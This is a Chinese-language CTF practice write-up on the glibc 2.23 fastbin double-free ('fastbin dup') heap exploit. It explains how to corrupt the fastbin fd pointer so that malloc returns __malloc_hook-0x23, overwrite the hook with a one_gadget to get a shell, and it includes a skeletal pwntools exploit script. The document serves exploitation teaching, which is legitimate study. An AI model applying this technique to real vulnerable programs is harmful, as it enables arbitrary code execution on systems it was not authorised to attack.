## 01_fastbin_dup_demo 堆利用练习

### 题目定位

- **类型**：glibc 堆利用基础，fastbin double free / fastbin dup。
- **目标**：通过构造 double free，控制 fastbin 链，劫持下一次 `malloc` 返回的指针，实现任意地址写。

### 题目设定（抽象描述，glibc 2.23 为例）

- 程序提供菜单操作：
  - `add(size)`：`malloc(size)` 分配块，保存指针到数组中。
  - `delete(idx)`：`free(ptr[idx])`，但没有将 `ptr[idx]` 置空，可能导致 double free。
  - `edit(idx, data)`：向 `ptr[idx]` 指向的块中写入数据。
- 槽点：
  - 对同一 `idx` 可多次调用 `delete`（double free）。
  - 或通过 UAF 在 free 后继续 `edit`。
- 保护信息（典型设置）：
  - glibc 2.23，开启 fastbin attack 经典路径。
  - 没有 tcache（老版本 glibc）。

### fastbin 基本回顾（简要）

- 小块（<= 0x80 一般）释放后，可能进入 fastbin 单向链表。
- double free 漏洞可以制造 **同一 chunk 地址出现在 fastbin 链多次** 的情况。
- 通过伪造 `fd` 指针，可令下一次 `malloc` 返回任意地址附近的指针。

### 解题思路总览

1. 申请若干个相同大小、落在 fastbin 范围内的 chunk（如 size=0x60）。
2. 对其中某一块执行 double free，制造 fastbin dup。
3. 利用 UAF/编辑功能，修改 fastbin 链表中的 `fd` 指针为目标地址（如 `__malloc_hook`-0x23）。
4. 连续 `malloc` 几次，让 fastbin 链弹出我们伪造的地址位置。
5. 对该位置写入 ROP gadget / `system` 地址等，最终在适当时机触发执行。

### 关键步骤拆解

#### 1. 布局：分配与释放

典型操作序列（伪代码）：

```text
idx0 = add(0x60)
idx1 = add(0x60)
idx2 = add(0x60)

delete(idx1)
delete(idx2)
delete(idx1)   # double free: idx1 指向的 chunk 被重复 free
```

此时 fastbin 链（以 size=0x70 类为例）大致为：

```text
fastbin[0x70] : chunk1 -> chunk2 -> chunk1
```

#### 2. 修改 fd 为目标地址

利用 UAF 功能（比如还能 `edit(idx1)`），可以修改某个 free 状态 chunk 的 `fd` 域：

- 把第二次出现的 `chunk1` 的 `fd` 改成「目标地址」（`target`）：
  - 常见目标如 `__malloc_hook - 0x23`。

这样，当再次 `malloc(0x60)` 时，fastbin 会返回：

1. 第一次 malloc：chunk1；
2. 第二次 malloc：chunk2；
3. 第三次 malloc：`target` 附近地址。

#### 3. 劫持 `__malloc_hook`（经典套路）

glibc 2.23 中：

- `__malloc_hook` 是一个函数指针，`malloc` 调用前会先检查并调用它（如果非空）。
- 若能将 `__malloc_hook` 改写为某个 gadget / `system` 等，则下一次 `malloc` 时会直接跳过去执行。

经典 payload：

1. 通过前面的 fastbin dup，使第三次 `malloc` 返回 `__malloc_hook - 0x23`。
2. 在该地址写入一段数据，使 `__malloc_hook` 覆盖为 `one_gadget` 或 `system` ROP 链。
3. 再次调用 `malloc`，触发 hook，获得 shell。

### 利用骨架（思路性 pwntools）

```python
from pwn import *

context.binary = elf = ELF('./pwn')
libc = ELF('./libc-2.23.so')

def add(size, data):
    # 伪代码，根据具体菜单实现
    pass

def delete(idx):
    pass

def edit(idx, data):
    pass

def main():
    # p = process('./pwn')
    p = remote('ip', port)

    # 布局
    a = add(0x60, b'A'*8)
    b = add(0x60, b'B'*8)
    c = add(0x60, b'C'*8)

    delete(b)
    delete(c)
    delete(b)   # double free

    # 计算目标地址
    libc_base = ...  # 一般需先泄露 libc，再计算
    malloc_hook = libc_base + libc.symbols['__malloc_hook']
    one_gadget = libc_base + 0xf1147  # 示例，需与 libc 版本对应

    target = malloc_hook - 0x23

    # 修改 fd 为 target
    edit(b, p64(target))

    # 重新申请，使 fastbin 返回 target
    add(0x60, b'X'*8)   # 返回 chunk1
    add(0x60, b'Y'*8)   # 返回 chunk2
    add(0x60, b'Z'*0x13 + p64(one_gadget))  # 返回 target，覆盖 __malloc_hook

    # 触发 malloc_hook
    add(0x10, b'AAAA')  # 调用 malloc 时跳到 one_gadget

    p.interactive()

if __name__ == '__main__':
    main()
```

### 总结要点

- fastbin dup 关键在于：
  - 有 double free 或 UAF；
  - 能修改 free 块的 `fd` 指针；
  - 控制 fastbin 链中下一个要返回的地址。
- 典型目标是各种 hook（`__malloc_hook/__free_hook`）或全局结构。
- 本练习抽象了经典 CTF 堆题（如某些 fastbin_dup_xxx 题），适合作为 fastbin 攻击的模板题。

### 常见坑 / 细节补充

- **1. glibc 版本差异**
  - fastbin dup / malloc hook 攻击在 glibc 2.23 上路径最经典；
  - 从 2.26+ 开始加入 tcache、对 fastbin 也有更多检查，很多旧套路不能直接照搬。

- **2. chunk size 与 fastbin 范围**
  - 只有落在 fastbin 范围的大小（如 0x20~0x70 一带，具体看版本）才会进入 fastbin；
  - 题目给的 `size` 参数如果不在范围内，就不能按本 writeup 的方式做 fastbin dup。

- **3. double free 保护**
  - 新版 glibc 对同一 chunk 的简单 double free 会立即报错退出；
  - 很多题目会通过「构造交叉双 free」或「伪造 chunk 头」来绕过简单检查，本练习 writeup 主要针对检查较弱的经典环境（如教学题 / 老版本 libc）。

